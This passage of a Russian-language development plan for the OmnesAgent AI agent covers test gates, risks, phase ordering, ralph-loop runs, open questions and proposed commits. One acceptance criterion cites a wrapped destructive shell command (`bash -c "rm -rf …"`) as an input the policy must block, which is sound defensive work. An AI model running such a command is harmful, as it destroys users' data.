| Ralph | `cargo test -p omnesagent-ralph` (OptimizeLoop, tie-break, plateau-эскалация) |
| Eval | `cargo test -p omnesagent-eval` + `omnesagent eval --regrade` |
| Скиллы | `node tools/validate-skills.js` + `node tools/run-evals.js` (0 ошибок, cosine < 0.75) |
| Goose-гварды | `cargo test -p omnesagent-runtime` (`<turn-budget>`, thinking-recovery, repetition, egress) |
| Ralph-раны | ob2h `ralph_report` (прогресс, debt-леджер, gain-метрики) + `ast_diff` между итерациями |
| AST-граф | ob2h `project_impact` перед правками в `policy.rs`/`history_window.rs`; `project_report` после |
| Полный гейт | `cargo fmt --all -- --check`, `cargo clippy --all-targets -- -D warnings`, `cargo test` |

## 9. Риски и митигации

| Риск | Митигация |
|---|---|
| Лицензионный (ELv2 `context-mode`) | Строгий clean-room; ревизия по `docs/algorithms.md`; запрет копирования кода |
| Регресс в God Node `policy.rs` | Blast Radius 🔴 HIGH: согласование интерфейса, полный тест-сьют, без смены публичных сигнатур |
| Расхождение «близнецов» (форк ↔ ob2h) | Паритет-матрица (как в спеке v1.9.9); единый источник — ob2h |
| Раздувание системного промпта скиллами | Обязательный Tier-2 collision-check перед добавлением скилла (ADR-I4) |
| Нестабильность FTS5 на Windows | `bundled` SQLite (уже используется в проекте); временный файл сессии; fallback на in-memory путь |
| S1 может быть недоступен (нет модели) | `is_available() == false` → fail-open: конвейер работает без S1-гейта |
| Внешние CLI дрейфуют (переход `gemini-cli` → `agy`) | `ExternalCliKind` вместо жёсткой зависимости (ADR-I5) |
| Рефакторинг `turn/mod.rs` (~201 КБ, Ф-I11) | 🔴 HIGH: поэтапный перенос по одной операции с полным прогоном сьюта; `ast_diff` между итерациями; рандеву-тесты хода до/после |
| goose-шаблоны (Apache-2.0) | Прямая адаптация допустима; уведомление — в `THIRD_PARTY.md` |
| Незакоммиченное дерево при старте ralph-ранов | Декомпозиция на коммиты до старта R-1 (Приложение D); `ralph_start` только на чистом дереве |

## 10. Вехи и порядок

```text
Ф-I1 (Tier-2 скиллы)      ──▶ Ф-I6 (eval v2: Tier-3, гейт SkillCreator)
Ф-I2 (CCR FTS5 + логи)    ──▶ Ф-I3 (LostBet + Backward FIFO + S1-гейт)
Ф-I4 (HookSystem + policy)──▶ Ф-I3 (AfterTool replace), Ф-I8 (Graph-First, /rewind), Ф-I10 (инспекторы)
Ф-I1 (протокол)  + Ф-I5 (Ralph Optimize) ──▶ Ф-I8, Ф-I12 (checks/RetryConfig)
Ф-I1 (guardrail-скиллы)   ──▶ Ф-I7 (providers/voice/kag)
Ф-I9 (MOIM/Thinking/Repetition) ──▶ Ф-I10 (ToolInspectionManager) ──▶ Ф-I11 (StateMachine/InBand)
Ф-I3 (S1-гейт) + Ф-I9     ──▶ Ф-I11 (ContextRelevance поверх Laya)
Ф-I5 + Ф-I11 (опц.)       ──▶ Ф-I12 (P2P ACP Roaming)
```

**Порядок исполнения:** Ф-I1 ✅ → Ф-I2 ✅ → Ф-I4 (остаток: I4.2b + I4.3) → Ф-I9 → Ф-I5 → Ф-I6 →
Ф-I3 → Ф-I10 → Ф-I11 → Ф-I7 → Ф-I8 → Ф-I12
(Ф-I9 — P0 из волны 1 roadmap, не зависит от hook-API и может идти сразу после Ф-I4;
Ф-I10/Ф-I11 — волна 2; Ф-I12 — волна 3; Ф-I6 синхронизирован с Ф-I5 по метрике).

### 10.1. Методология исполнения — ob2h + AST + Ralph Loop

Каждая оставшаяся фаза исполняется как **ralph-цикл** поверх спеки в `openspec/changes/<slug>/`
(формат — как у [`ob2h-v2-followup-rebrand`](./openspec/changes/ob2h-v2-followup-rebrand/):
`proposal.md` + `tasks.md`). Протокол на задачу (T-NN из `tasks.md`):

1. **Контекст:** ob2h `ralph_context(run_id, task_id)` — фрагмент спеки, негативный опыт
   (`lessons`), reuse-кандидаты из AST-графа, инварианты, God Nodes.
2. **Pre-flight:** ob2h `project_impact(symbol_or_path)` перед правкой; для 🔴 HIGH (`policy.rs`,
   `history_window.rs`, `turn/mod.rs`) — сначала согласование интерфейса (правило §12.1).
3. **Реализация:** TDD по скиллу `test-driven-development`; шаги малые, тесты рядом с кодом.
4. **Фиксация итерации:** ob2h `ralph_iteration(run_id, task_id, n, hypothesis, plan, result,
   tests_summary, findings[], git_before, git_after)` — авто-вердикт **только по объективным
   тестовым сигналам** (ADR-K4); findings: `hypothesis / gotcha / decision / constraint / deferred`
   (deferred = Ponytail-маркер `{ceiling, upgrade_trigger}`).
5. **AST-дельта:** ob2h `ast_diff(from=<iteration>)` между итерациями — символьный ревью изменений
   без git-диффа; `ast_history` — хронология символа.
6. **Гейты приёмки:** `cargo test -p <crate>` фазы + общий гейт (`cargo fmt --all -- --check`,
   `cargo clippy --all-targets -- -D warnings`); для скиллов — `node tools/validate-skills.js`.
7. **Эскалация плато:** `is_plateau` (одинаковый failure-fingerprint на окне) → fresh-context
   adversarial ревью (до реализации Ф-I5.3 — вручную/скиллом `doubt-driven-development`) → смена
   подхода, не повтор.
8. **Гигиена рана:** `ralph_start` только на чистом дереве; один коммит — одна подзадача
   (conventional commits); итоги рана — `ralph_report` + публикация gotchas в ob2h (ADR-I8).

### 10.2. Декомпозиция на ralph-раны (после коммита текущего дерева)

| Ран | Слаг (`openspec/changes/…`) | Объём | Цель (`goal`) | Основные гейты |
|---|---|---|---|---|
| **R-1** | `improvements-i4-active-hooks` | Ф-I4 остаток: I4.2b (декомпозиция + wiring в пайплайн), I4.3 (Graph-First, Shadow, AfterTool→CCR) | Активный hook-контракт подключён к turn-пайплайну | `cargo test -p omnesagent-runtime` |
| **R-2** | `improvements-i9-turn-guards` | Ф-I9 (I9.1–I9.3) | MOIM + ThinkingRecovery + RepetitionInspector | `cargo test -p omnesagent-runtime` |
| **R-3** | `improvements-i5-ralph-optimize` | Ф-I5 (I5.1–I5.6) | Ralph Optimize + эскалация плато + stdin cross-CLI | `cargo test -p omnesagent-ralph`, `-p omnesagent-tools` |
| **R-4** | `improvements-i6-eval-v2` | Ф-I6 (I6.1–I6.5) | Tier-2/3 грейдеры, `--regrade`, гейт SkillCreator | `cargo test -p omnesagent-eval` |
| **R-5** | `improvements-i3-ccr-adaptive` | Ф-I3 (I3.1–I3.4) | LostBet + Backward FIFO + budgeted greedy + S1-гейт | `cargo test -p omnesagent-compression`, `-p omnesagent-runtime` |
| **R-6** | `improvements-i10-tool-inspectors` | Ф-I10 (I10.1–I10.2) | ToolInspectionManager + hooks.json | `cargo test -p omnesagent-runtime` |
| **R-7** | `improvements-i11-state-machine` | Ф-I11 (I11.1–I11.3) | StateMachine + InBand + ContextRelevance | полный `omnesagent-runtime` + рандеву-тесты |
| **R-8** | `improvements-i7-guardrails` | Ф-I7 (I7.1–I7.5) | Rationale-узлы, guard-скиллы, VAD/Live | `cargo test -p omnesagent-kag`, `-p omnesagent-providers` |
| **R-9** | `improvements-i8-checkpoint` | Ф-I8 (I8.1–I8.3) | Shadow Checkpoint `/rewind`, Graph-First по умолчанию | интеграционный тест отката |
| **R-10** | `improvements-i12-acp-roaming` | Ф-I12 (I12.1–I12.2) | checks/RetryConfig + P2P ACP Roaming | тесты рала + P2P-подключения |

Старт рана: ob2h `ralph_start(project_id="omnes-agent", feature_slug=<слаг>, goal=…,
max_iterations_per_task=5)`. Порядок ранов = порядку исполнения выше; **R-2, R-3, R-4 независимы
между собой** (разные крейты) и могут идти параллельно после R-1.

## 11. Открытые вопросы для владельца

1. **Ф-I7.1:** переводить ли Gemini-провайдер на Interactions API сейчас или ограничиться guard-skill
   и миграционной справкой?
2. **Ф-I5.1:** какой `eval_cmd` считать канонической метрикой для `Ralph Optimize` в этом репозитории —
   `omnesagent eval --suite …` или внешний `ob2h bench all`?
3. **Ф-I8.1 (решено):** `/rewind` реализован как общая команда (`BuiltinCommandId::Rewind`,
   surfaces `channel|tui|desktop`) с серверным диспатчером; функциональный RPC `session/rewind` для
   omnescode TUI — отдельным изменением (запрет добавления фич в транзитный `omnesagent-runtime`).
4. **Ф-I8.3 (решено):** Mermaid call-flow вынесен в отдельную спеку — вне объёма PLAN.
5. **Ф-I1.2:** нужны ли все 9 скиллов сразу, или стартовать с 5 приоритетных
   (`doubt-driven`, `constraint-driven`, `context-engineering`, `spec-driven`, `planning-and-task-breakdown`)?
6. **Дерево (rev. 2):** закоммитить текущие uncommitted-работы до старта R-1 по декомпозиции из
   Приложения D — или позволить ralph-ранам коммитить поверх?
7. **Ф-I9–Ф-I12 (rev. 2):** включать ли goose-блок (S8) в эту спеку целиком (как сейчас) или
   вынести Ф-I11 (рефакторинг `turn/mod.rs`, 🔴 HIGH) в отдельную спеку?

## 12. Правила выполнения

1. Перед правкой символа — ob2h `project_impact`; для 🔴 HIGH (`policy.rs`) — согласование интерфейса.
2. Лицензии: MIT/Apache-2.0 — переносим с уведомлением в `THIRD_PARTY.md`; ELv2 — только clean-room.
3. Строка «As-Is» из `omnes-improvements` **проверяется по коду** перед реализацией (см. §4.3 — три
   расхождения уже выявлены).
4. Один коммит — одна фаза/подзадача; conventional commits;
   без ботовой/AI-атрибуции (`backend/AGENTS.md`).
5. Изменения, затрагивающие доверительные границы (автономия, санбокс, allowlist), обязаны явно
   описывать поведение и риск.

---

## Приложение A. Матрица «разрыв → фаза → критерий»

| Разрыв | Фаза | Критерий (кратко) |
|---|---|---|
| G1 (потеря середины логов) | Ф-I2.3 | строка 250/500 находится через `ccr_search` |
| G2 (CCR без поиска) | Ф-I2.2 | FTS5 Porter+Trigram + RRF, `CcrSearchHit` |
| G3 (нет `ccr_search`) | Ф-I2.4 ✅ | инструмент зарегистрирован, read-only |
| G4 (нет LostBet) | Ф-I3.1 | лимиты `T` растут после «потерянной ставки» |
| G5 (нет Backward FIFO) | Ф-I3.2-3.3 | ≥80 % экономии токенов без потери точности |
| G6 (нет Optimize) | Ф-I5.1-5.2 | `results.tsv`, `readonly_paths`-guard, tie-break |
| G7 (плато/инъекция CLI) | Ф-I5.3-5.4 | doubt-промпт без `CLAIM`; stdin-only |
| G8 (нет Tier-2/3) | Ф-I1, Ф-I6 | 0 ошибок validate; `--regrade` без executor |
| G9 (SkillCreator без гейта) | Ф-I6.5 | коллизия < 0.75 обязательна |
| G10 (неполный хук-контракт) | Ф-I4.1 ✅; I4.2b/I4.3 ⬜ | события + таймаут 2 с — есть; Registry/Planner/Aggregator и wiring в пайплайн — Ф-I4.2b/I4.3 |
| G11 (нет Build File Protection) | Ф-I4.5 | `Cargo.toml` → подтверждение |
| G12 (`parseShell` обёрток) | Ф-I4.4 | `bash -c "rm -rf …"` блокируется с разбором |
| G13 (нет Rationale-узлов) | Ф-I7.4 | узлы видны в графе |
| G14 (дрейф внешних API) | Ф-I1.5, Ф-I7 | guard-skill + миграционная справка |
| G15 (нет MOIM/ThinkingRecovery/Repetition) | Ф-I9 | `<turn-budget>` при остатке ≤20 %; 3 повтора tool call → прерывание; thinking-ход восстанавливается |
| G16 (нет ToolInspectionManager/hooks.json) | Ф-I10 | egress-блок; adversary fail-open; StopHook `block_cap` |
| G17 (монолит `turn/mod.rs`) | Ф-I11 | операции изолированы; InBand сохраняет KV-кэш |
| G18 (нет checks/RetryConfig/P2P) | Ф-I12 | check с `tools`-allowlist; P2P без открытых портов |

## Приложение B. Адаптация формулировок roadmap к терминам проекта

| Roadmap `omnes-improvements` | Термины OmnesAgent |
|---|---|
| «`AUTO_EDIT` понижается до `ASK_USER`» | `AutonomyLevel::Full` → требуется явное подтверждение операции записи |
| «`SystemOne::ask(Question::Score)`» | `SystemOne::decide(state, &[Question::Score { .. }])` |
| «`omnesagent-api/src/vad.rs`» | верно — трейт `Vad` + `NoopVad` (реализации нет) |
| «FK провайдер: Interactions API» | сейчас REST `v1beta :generateContent` (+CloudCode PA) |
| «recall-all@k/any-hit@k отсутствуют» | в `omnesagent-kag::bench` **уже есть** (относится к ob2h-близнецу) |
| «пассивные хуки» | модифицирующий API уже есть; нет `ReplaceOutput`/planner/aggregator/timeout |

## Приложение C. Ссылки

- `C:\Projects\omnes-improvements\docs\08-applicability-matrix.md` (синергии S1–S7, анти-паттерны)
- `C:\Projects\omnes-improvements\docs\09-roadmap.md` (волны P0/P1/P2)
- `C:\Projects\omnes-improvements\docs\integration\omnes-agent.md` (блоки 1–5, чек-лист §6)
- `C:\Projects\omnes-improvements\integration-kits\omnes-agent\` (кит: скиллы, персоны, Node-инструменты)
- `C:\Projects\omnes-improvements\vendor\MANIFEST.md` (SHA вендорных снимков, лицензии)
- ob2h: `docs/algorithms.md` у `context-mode` — единственный источник для clean-room (S1)

## Приложение D. Инвентарь рабочего дерева (uncommitted, 2026-12-12) → предлагаемые коммиты

Рабочее дерево: +1747/−192 в 29 отслеживаемых файлах + 10 новых модулей. Предлагаемая декомпозиция
(порядок — по зависимостям крейтов; решение за владельцем — §11, вопрос 6):

| № | Коммит (предлагаемый) | Файлы | Фаза |
|---|---|---|---|
| 1 | `feat(compression): ccr fts5 store + log offload to ccr` | `ccr_fts.rs` (новый), `ccr_store.rs`, `smart_crusher.rs`, `lib.rs`, `omnesagent-compression/Cargo.toml`, `results_collect.rs` (точка вызова CCR) | Ф-I2 |
| 2 | `feat(tools): ccr_search/ccr_retrieve read-only tools` | `ccr_tool.rs` (новый), `tools/lib.rs`, `tools/Cargo.toml`, `attribution.rs` | Ф-I2 |
| 3 | `feat(api): active hook contract (ReplaceOutput, SessionStart, ToolSelection)` | `api/hook.rs` | Ф-I4.1 |
| 4 | `feat(runtime): per-hook timeout + run-methods for new events` | `hooks/runner.rs` | Ф-I4.2a |
| 5 | `feat(config): shell wrapper AST + build file protection` | `policy.rs`, `presets.rs`, `schema/autonomy_security.rs`, `schema/profiles_bundles.rs` | Ф-I4.4/I4.5 |
| 6 | `feat(runtime): approval requirement for args + build-file gate wiring` | `approval/mod.rs`, `turn/approval_gate.rs`, `turn/call_prep.rs`, `agent/tool_execution.rs`, `tools/mod.rs` | Ф-I4.5 |
| 7 | `feat(eval): lenient suite loading + suite timing + report` | `eval/case.rs`, `eval/runner.rs`, `eval/report.rs`, `eval/README.md` | eval-hardening (`PLAN_EVAL_HARNESS_TEST`) |
| 8 | `feat(agents): skills pack + personas + tier-2 tooling` | `.agents/skills/*` (12), `.agents/personas/`, `tools/`, `evals/`, `THIRD_PARTY.md`, `THIRD_PARTY_LICENSES/`, `AGENTS.md`, `.gitignore`, `check.ps1` | Ф-I1 |

Примечания: `backend/Cargo.lock` — в коммиты 1–2 (зависимость `rusqlite`);
`.agents/skills/ob2h/SKILL.md` (изменён) — в коммит 8 или отдельным `docs(agents)`-коммитом.

## Журнал исполнения (12.12.2026)

- **v1.1.0 (rev. 2, вторая волна):**
  1. Источник обновлён: в `omnes-improvements` добавлены разбор `goose` (`docs/10-goose.md`),
     синергия **S8** и Блок 6 инженерной спеки — в спеку добавлены разрывы **G15–G18** и фазы
     **Ф-I9–Ф-I12** (MOIM/`ThinkingRecovery`/`RepetitionInspector`; `ToolInspectionManager` +
     `hooks.json`; StateMachine + InBand; checks/RetryConfig + P2P ACP Roaming).
  2. Ревизия рабочего дерева (`git diff --stat` + grep-аудит + инкрементальный AST-скан ob2h,
     47 394 узла): обнаружена незакоммиченная реализация **Ф-I4.1 ✅, Ф-I4.2 🟡, Ф-I4.4/I4.5 ✅,
     Ф-I2 ✅** и отдельной eval-hardening линии — статусы фаз и разрывов обновлены (G3 ✅, G10 🟡),
     инвентарь и предложение по коммитам — **Приложение D**.
  3. Добавлена методология исполнения **ob2h + AST + Ralph Loop** (§10.1) и декомпозиция на
     **10 ralph-ранов** R-1…R-10 (§10.2); обновлены граф зависимостей, порядок исполнения и риски.
- **v1.0.0 (утро):** составлена спека по `C:\Projects\omnes-improvements`.
- Методология: ob2h AST-скан (`project_scan` инкрементально; граф 47 133 → 47 394 узла),
  `project_report` (God Nodes, 18 хабов), `project_impact` (`CcrStore` 🟢 LOW, `SecurityPolicy` 🔴 HIGH),
  `project_graph_search`, `memory_search`, прямой код-аудит.
- v1.0.0: 14 разрывов (G1–G14), 8 фаз (Ф-I1…Ф-I8), 8 ADR (I1–I8), 3 расхождения с исходной спекой
  уточнены по коду (§4.3).
- **Итог rev. 2:** 18 разрывов (G1–G18), 12 фаз (Ф-I1…Ф-I12), 10 ralph-ранов; спека ждёт
  утверждения владельцем (§11 — 7 открытых вопросов).
